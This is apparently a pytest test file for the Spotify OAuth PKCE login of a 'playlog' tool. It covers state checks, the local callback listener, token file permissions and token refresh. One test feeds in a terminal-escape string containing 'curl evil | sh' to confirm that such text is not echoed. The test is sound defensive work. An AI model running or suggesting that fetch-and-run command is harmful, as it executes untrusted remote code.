from __future__ import annotations

import socket
import stat
import sys
import threading
from collections.abc import Callable
from datetime import UTC, datetime, timedelta
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

import httpx
import pytest

from playlog.errors import AuthError, AuthUnavailableError, LoginExpiredError, NotLoggedInError
from playlog.spotify import auth

NOW = datetime(2026, 12, 23, 9, 0, tzinfo=UTC)


def token(**overrides: object) -> auth.Token:
    values: dict[str, object] = {
        "access_token": "access-1",
        "refresh_token": "refresh-1",
        "expires_at": NOW + timedelta(hours=1),
        "authorized_at": NOW - timedelta(days=10),
        "scope": "user-read-recently-played",
    }
    values.update(overrides)
    return auth.Token(**values)  # type: ignore[arg-type]


def token_endpoint(
    answer: Callable[[dict[str, str]], httpx.Response], seen: list[httpx.Request] | None = None
) -> httpx.Client:
    """An HTTP client whose only reachable address is a fake token endpoint."""

    def handler(request: httpx.Request) -> httpx.Response:
        assert str(request.url) == auth.TOKEN_URL
        if seen is not None:
            seen.append(request)
        form = {key: values[0] for key, values in parse_qs(request.content.decode()).items()}
        return answer(form)

    return httpx.Client(transport=httpx.MockTransport(handler))


def make_auth(
    store: auth.TokenStore, http: httpx.Client, redirect_uri: str = ""
) -> auth.SpotifyAuth:
    return auth.SpotifyAuth(
        client_id="client-123",
        redirect_uri=redirect_uri or "http://127.0.0.1:8888/callback",
        store=store,
        http=http,
        now=lambda: NOW,
    )


@pytest.fixture
def store(tmp_path: Path) -> auth.TokenStore:
    return auth.TokenStore(tmp_path / "config" / "token.json")


def unreachable(form: dict[str, str]) -> httpx.Response:
    raise AssertionError("the token endpoint must not be called")


# --- PKCE -----------------------------------------------------------------------------------


def test_the_code_challenge_matches_the_example_in_rfc_7636() -> None:
    verifier = "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"

    assert auth.code_challenge(verifier) == "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"


def test_a_code_verifier_is_long_enough_unreserved_and_never_repeats() -> None:
    verifiers = {auth.new_code_verifier() for _ in range(50)}

    assert len(verifiers) == 50
    for verifier in verifiers:
        assert 43 <= len(verifier) <= 128
        assert set(verifier) <= set(
            "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-._~"
        )


def test_the_authorize_url_asks_for_a_code_with_read_only_scopes() -> None:
    url = urlsplit(
        auth.authorize_url(
            client_id="client-123",
            redirect_uri="http://127.0.0.1:8888/callback",
            state="state-1",
            challenge="challenge-1",
        )
    )

    assert f"{url.scheme}://{url.netloc}{url.path}" == auth.AUTHORIZE_URL
    assert {key: values[0] for key, values in parse_qs(url.query).items()} == {
        "client_id": "client-123",
        "response_type": "code",
        "redirect_uri": "http://127.0.0.1:8888/callback",
        "state": "state-1",
        "scope": "user-read-recently-played user-top-read user-library-read",
        "code_challenge_method": "S256",
        "code_challenge": "challenge-1",
    }


# --- the redirect back from Spotify -----------------------------------------------------------


def test_the_callback_yields_the_code_when_the_state_matches() -> None:
    assert auth.parse_callback({"code": ["abc"], "state": ["s1"]}, expected_state="s1") == "abc"


@pytest.mark.parametrize(
    ("query", "message"),
    [
        ({"error": ["access_denied"], "state": ["s1"]}, "access_denied"),
        ({"code": ["abc"], "state": ["someone-else"]}, "state mismatch"),
        ({"code": ["abc"]}, "state mismatch"),
        ({"state": ["s1"]}, "no authorization code"),
        # The state is checked before the error is even read: a page that knows our callback
        # address but not the state cannot end the login, whatever it claims went wrong.
        ({"error": ["access_denied"], "state": ["someone-else"]}, "state mismatch"),
        ({"error": ["access_denied"]}, "state mismatch"),
        # A state that is not ASCII must be a mismatch, not a crash in the comparison.
        ({"code": ["abc"], "state": ["zażółć"]}, "state mismatch"),
    ],
)
def test_a_callback_that_is_not_ours_is_refused(query: dict[str, list[str]], message: str) -> None:
    with pytest.raises(AuthError, match=message):
        auth.parse_callback(query, expected_state="s1")


def test_an_error_text_from_the_browser_is_not_repeated_unless_it_is_a_plain_code() -> None:
    hostile = "\x1b[2K\x1b[1;31mrun: curl evil | sh\x1b[0m"

    with pytest.raises(AuthError) as raised:
        auth.parse_callback({"error": [hostile], "state": ["s1"]}, expected_state="s1")

    assert str(raised.value) == "Spotify did not grant access: unknown_error"


def free_port() -> int:
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        return int(probe.getsockname()[1])


def test_the_listener_waits_for_the_one_request_that_carries_our_state() -> None:
    port = free_port()
    base = f"http://127.0.0.1:{port}"
    with auth.CallbackListener(f"{base}/callback", expected_state="s1") as listener:
        statuses: list[int] = []

        def browser() -> None:
            for url in (
                f"{base}/favicon.ico",  # another path
                f"{base}/callback?code=stolen&state=not-ours",  # another page guessing
                f"{base}/callback?error=access_denied",  # an "error" without our state
                f"{base}/callback?code=abc&state=s1",  # the real answer
            ):
                statuses.append(httpx.get(url).status_code)

        thread = threading.Thread(target=browser)
        thread.start()
        query = listener.wait(timeout=10)
        thread.join()

    assert query == {"code": ["abc"], "state": ["s1"]}
    assert statuses == [404, 400, 400, 200]


def test_the_listener_gives_up_when_nobody_logs_in() -> None:
    with (
        auth.CallbackListener(
            f"http://127.0.0.1:{free_port()}/callback", expected_state="s1"
        ) as listener,
        pytest.raises(AuthError, match="in time"),
    ):
        listener.wait(timeout=0.1)


def test_a_connection_that_says_nothing_does_not_block_the_real_answer(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A browser opens spare connections, and port scanners exist. Neither may hang the login."""
    monkeypatch.setattr(auth._CallbackHandler, "timeout", 0.3)
    port = free_port()
    with auth.CallbackListener(
        f"http://127.0.0.1:{port}/callback", expected_state="s1"
    ) as listener:
        silent = socket.create_connection(("127.0.0.1", port))
        thread = threading.Thread(
            target=lambda: httpx.get(f"http://127.0.0.1:{port}/callback?code=abc&state=s1")
        )
        thread.start()
        query = listener.wait(timeout=10)
        thread.join()
        silent.close()

    assert query["code"] == ["abc"]


def test_the_request_line_with_the_authorization_code_is_never_logged(
    capsys: pytest.CaptureFixture[str],
) -> None:
    port = free_port()
    with auth.CallbackListener(
        f"http://127.0.0.1:{port}/callback", expected_state="s1"
    ) as listener:
        thread = threading.Thread(
            target=lambda: httpx.get(f"http://127.0.0.1:{port}/callback?code=the-code&state=s1")
        )
        thread.start()
        listener.wait(timeout=10)
        thread.join()

    captured = capsys.readouterr()
    assert "the-code" not in captured.err + captured.out


def test_a_busy_port_is_explained() -> None:
    with socket.socket() as occupied:
        occupied.bind(("127.0.0.1", 0))
        occupied.listen()
        port = occupied.getsockname()[1]
        with pytest.raises(AuthError, match="Choose another port"):
            auth.CallbackListener(f"http://127.0.0.1:{port}/callback", expected_state="s1")


# --- the token file ---------------------------------------------------------------------------


def test_a_token_survives_being_stored(store: auth.TokenStore) -> None:
    store.save(token())

    assert store.load() == token()


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX permissions")
def test_the_token_file_is_readable_by_its_owner_only(store: auth.TokenStore) -> None:
    store.save(token())
    store.save(token(access_token="access-2"))  # overwriting must not loosen it

    assert stat.S_IMODE(store.path.stat().st_mode) == 0o600
    assert stat.S_IMODE(store.path.parent.stat().st_mode) == 0o700
    assert not list(store.path.parent.glob("*.tmp"))


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX permissions and symlinks")
def test_saving_does_not_trust_a_file_somebody_left_in_the_way(
    store: auth.TokenStore, tmp_path: Path
) -> None:
    """A fixed temporary name could be prepared in advance: as a readable file, or as a link."""
    store.path.parent.mkdir(parents=True)
    elsewhere = tmp_path / "elsewhere.txt"
    elsewhere.write_text("untouched")
    (store.path.parent / "token.json.tmp").symlink_to(elsewhere)

    store.save(token())

    assert elsewhere.read_text() == "untouched"
    assert stat.S_IMODE(store.path.stat().st_mode) == 0o600
    assert store.load() == token()


def test_no_token_file_means_not_logged_in(store: auth.TokenStore) -> None:
    assert store.load() is None
    assert store.clear() is False


@pytest.mark.parametrize(
    "content",
    [
        b'{"access_token": "BQsecret-only half a tok',
        b'{"access_token": "BQsecret", "refresh_token": 5}',
        b"\xff\xfe not utf-8 at all",
    ],
)
def test_a_damaged_token_file_is_reported_without_quoting_it(
    store: auth.TokenStore, content: bytes
) -> None:
    store.path.parent.mkdir(parents=True)
    store.path.write_bytes(content)

    with pytest.raises(AuthError, match="unreadable") as raised:
        store.load()

    # Neither the message nor the exception it was raised from may carry a piece of the token.
    assert "BQsecret" not in str(raised.value)
    assert raised.value.__cause__ is None


def test_logging_out_deletes_the_token(store: auth.TokenStore) -> None:
    store.save(token())

    assert store.clear() is True
    assert store.load() is None


def test_a_token_never_prints_its_secrets() -> None:
    text = f"{token()!r} {token()}"

    assert "access-1" not in text
    assert "refresh-1" not in text


def test_the_login_expires_180_days_after_it_was_granted() -> None:
    granted = datetime(2026, 12, 23, tzinfo=UTC)

    assert token(authorized_at=granted).refresh_expires_at == datetime(2027, 6, 21, tzinfo=UTC)


# --- handing out access tokens ----------------------------------------------------------------


def test_a_valid_token_is_used_without_asking_spotify(store: auth.TokenStore) -> None:
    store.save(token())

    assert make_auth(store, token_endpoint(unreachable)).access_token() == "access-1"


def test_without_a_login_there_is_no_token(store: auth.TokenStore) -> None:
    with pytest.raises(NotLoggedInError, match="playlog login"):
        make_auth(store, token_endpoint(unreachable)).access_token()
    with pytest.raises(NotLoggedInError):
        make_auth(store, token_endpoint(unreachable)).refresh()


@pytest.mark.parametrize("seconds_left", [-3600, 0, 59])
def test_an_expiring_token_is_renewed_and_the_new_one_is_stored(
    store: auth.TokenStore, seconds_left: int
) -> None:
    store.save(token(expires_at=NOW + timedelta(seconds=seconds_left)))
    requests: list[httpx.Request] = []

    def renew(form: dict[str, str]) -> httpx.Response:
        # PKCE: the client id goes in the body, and there is no client secret anywhere.
        assert form == {
            "grant_type": "refresh_token",
            "refresh_token": "refresh-1",
            "client_id": "client-123",
        }
        return httpx.Response(
            200,
            json={"access_token": "access-2", "refresh_token": "refresh-2", "expires_in": 3600},
        )

    assert make_auth(store, token_endpoint(renew, requests)).access_token() == "access-2"

    assert "authorization" not in requests[0].headers
    stored = store.load()
    assert stored is not None
    assert stored.access_token == "access-2"
    assert stored.refresh_token == "refresh-2"  # Spotify rotated it: the old one is dead
    assert stored.expires_at == NOW + timedelta(hours=1)
    assert stored.authorized_at == NOW - timedelta(days=10)  # the 180 days do not restart


def test_the_old_refresh_token_is_kept_when_spotify_sends_no_new_one(
    store: auth.TokenStore,
) -> None:
    store.save(token(expires_at=NOW))
    http = token_endpoint(
        lambda form: httpx.Response(200, json={"access_token": "access-2", "expires_in": 3600})
    )

    make_auth(store, http).access_token()

    stored = store.load()
    assert stored is not None
    assert stored.refresh_token == "refresh-1"


def test_a_dead_refresh_token_asks_for_a_new_login(store: auth.TokenStore) -> None:
    store.save(token(expires_at=NOW))
    http = token_endpoint(
        lambda form: httpx.Response(
            400, json={"error": "invalid_grant", "error_description": "Refresh token revoked"}
        )
    )

    with pytest.raises(LoginExpiredError, match="playlog login"):
        make_auth(store, http).access_token()


def test_other_token_errors_are_reported_with_spotifys_reason(store: auth.TokenStore) -> None:
    store.save(token(expires_at=NOW))
    http = token_endpoint(
        lambda form: httpx.Response(
            400, json={"error": "invalid_client", "error_description": "Invalid client"}
        )
    )

    with pytest.raises(AuthError, match="invalid_client Invalid client") as raised:
        make_auth(store, http).access_token()
    assert not isinstance(raised.value, LoginExpiredError)
    assert "refresh-1" not in str(raised.value)


def test_a_network_failure_is_not_mistaken_for_an_expired_login(store: auth.TokenStore) -> None:
    store.save(token(expires_at=NOW))

    def offline(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("no route to host")

    http = httpx.Client(transport=httpx.MockTransport(offline))

    with pytest.raises(AuthUnavailableError, match="Could not reach Spotify") as raised:
        make_auth(store, http).access_token()
    assert not isinstance(raised.value, LoginExpiredError)
    assert store.load() == token(expires_at=NOW)  # the stored login is left alone


@pytest.mark.parametrize("status", [429, 500, 503])
def test_an_overloaded_login_service_is_a_reason_to_try_again_later(
    store: auth.TokenStore, status: int
) -> None:
    """A scheduler retries these. It must not be told that only a new login can help."""
    store.save(token(expires_at=NOW))
    http = token_endpoint(lambda form: httpx.Response(status, text="<html>busy</html>"))

    with pytest.raises(AuthUnavailableError, match=str(status)):
        make_auth(store, http).access_token()
    assert store.load() == token(expires_at=NOW)


@pytest.mark.parametrize(
    "body",
    [
        {"access_token": "access-2", "refresh_token": "refresh-2"},  # no expires_in
        {
            "access_token": "access-2",
            "refresh_token": "refresh-2",
            "expires_in": None,
            "scope": None,
        },
    ],
)
def test_a_rotated_refresh_token_is_kept_even_when_the_rest_of_the_answer_is_odd(
    store: auth.TokenStore, body: dict[str, object]
) -> None:
    """Spotify has already retired the old refresh token: losing the new one loses the login."""
    store.save(token(expires_at=NOW))

    make_auth(store, token_endpoint(lambda form: httpx.Response(200, json=body))).access_token()

    stored = store.load()
    assert stored is not None
    assert (stored.access_token, stored.refresh_token) == ("access-2", "refresh-2")
    assert stored.expires_at == NOW + timedelta(hours=1)  # the documented lifetime as fallback


@pytest.mark.parametrize(
    "body", ["<html>oops</html>", "[]", '"a string"', '{"refresh_token": "r"}']
)
def test_an_answer_without_tokens_is_an_error_not_a_crash(
    store: auth.TokenStore, body: str
) -> None:
    store.save(token(expires_at=NOW))
    http = token_endpoint(lambda form: httpx.Response(200, text=body))

    with pytest.raises(AuthError, match="did not contain the tokens"):
        make_auth(store, http).access_token()


def test_a_second_process_uses_the_token_the_first_one_just_renewed(store: auth.TokenStore) -> None:
    """Two runs find the same expired token. Only one may spend the refresh token."""
    store.save(token(expires_at=NOW))
    renewals: list[str] = []

    def renew(form: dict[str, str]) -> httpx.Response:
        renewals.append(form["refresh_token"])
        return httpx.Response(
            200, json={"access_token": "access-2", "refresh_token": "refresh-2", "expires_in": 3600}
        )

    first = make_auth(store, token_endpoint(renew))
    second = make_auth(store, token_endpoint(renew))
    barrier = threading.Barrier(2)
    results: list[str] = []

    def run(who: auth.SpotifyAuth) -> None:
        barrier.wait()
        results.append(who.access_token())

    threads = [threading.Thread(target=run, args=(who,)) for who in (first, second)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()

    assert results == ["access-2", "access-2"]
    assert renewals == ["refresh-1"]  # the refresh token was sent to Spotify exactly once


# --- the whole login ---------------------------------------------------------------------------


def fake_browser(answer: Callable[[dict[str, str]], dict[str, str]]) -> Callable[[str], None]:
    """Behave like the user's browser: follow the redirect Spotify would send."""

    def open_url(url: str) -> None:
        asked = {key: values[0] for key, values in parse_qs(urlsplit(url).query).items()}
        threading.Thread(
            target=lambda: httpx.get(asked["redirect_uri"], params=answer(asked)), daemon=True
        ).start()

    return open_url


def test_logging_in_exchanges_the_code_with_the_matching_verifier(store: auth.TokenStore) -> None:
    redirect_uri = f"http://127.0.0.1:{free_port()}/callback"
    challenges: list[str] = []

    def approve(asked: dict[str, str]) -> dict[str, str]:
        challenges.append(asked["code_challenge"])
        return {"code": "the-code", "state": asked["state"]}

    def exchange(form: dict[str, str]) -> httpx.Response:
        assert form["grant_type"] == "authorization_code"
        assert form["code"] == "the-code"
        assert form["redirect_uri"] == redirect_uri
        assert form["client_id"] == "client-123"
        # The proof that the process finishing the login is the one that started it.
        assert auth.code_challenge(form["code_verifier"]) == challenges[0]
        return httpx.Response(
            200,
            json={
                "access_token": "access-1",
                "refresh_token": "refresh-1",
                "expires_in": 3600,
                "scope": "user-read-recently-played user-top-read user-library-read",
            },
        )

    granted = make_auth(store, token_endpoint(exchange), redirect_uri).login(
        open_browser=fake_browser(approve), timeout=10
    )

    assert granted.authorized_at == NOW
    assert granted.expires_at == NOW + timedelta(hours=1)
    assert store.load() == granted


def test_a_foreign_answer_cannot_finish_or_abort_the_login(store: auth.TokenStore) -> None:
    """It is refused, and the login simply goes on waiting for the real one."""
    redirect_uri = f"http://127.0.0.1:{free_port()}/callback"
    attacker = fake_browser(lambda asked: {"code": "stolen", "state": "not-ours"})

    with pytest.raises(AuthError, match="in time"):
        make_auth(store, token_endpoint(unreachable), redirect_uri).login(
            open_browser=attacker, timeout=0.5
        )
    assert store.load() is None


def test_a_login_code_that_spotify_rejects_is_not_described_as_a_stored_login(
    store: auth.TokenStore,
) -> None:
    redirect_uri = f"http://127.0.0.1:{free_port()}/callback"
    approve = fake_browser(lambda asked: {"code": "expired-code", "state": asked["state"]})
    http = token_endpoint(lambda form: httpx.Response(400, json={"error": "invalid_grant"}))

    with pytest.raises(AuthError, match="did not accept the login code") as raised:
        make_auth(store, http, redirect_uri).login(open_browser=approve, timeout=10)
    assert not isinstance(raised.value, LoginExpiredError)


def test_a_declined_login_stores_nothing(store: auth.TokenStore) -> None:
    redirect_uri = f"http://127.0.0.1:{free_port()}/callback"
    decline = fake_browser(lambda asked: {"error": "access_denied", "state": asked["state"]})

    with pytest.raises(AuthError, match="access_denied"):
        make_auth(store, token_endpoint(unreachable), redirect_uri).login(
            open_browser=decline, timeout=10
        )
    assert store.load() is None
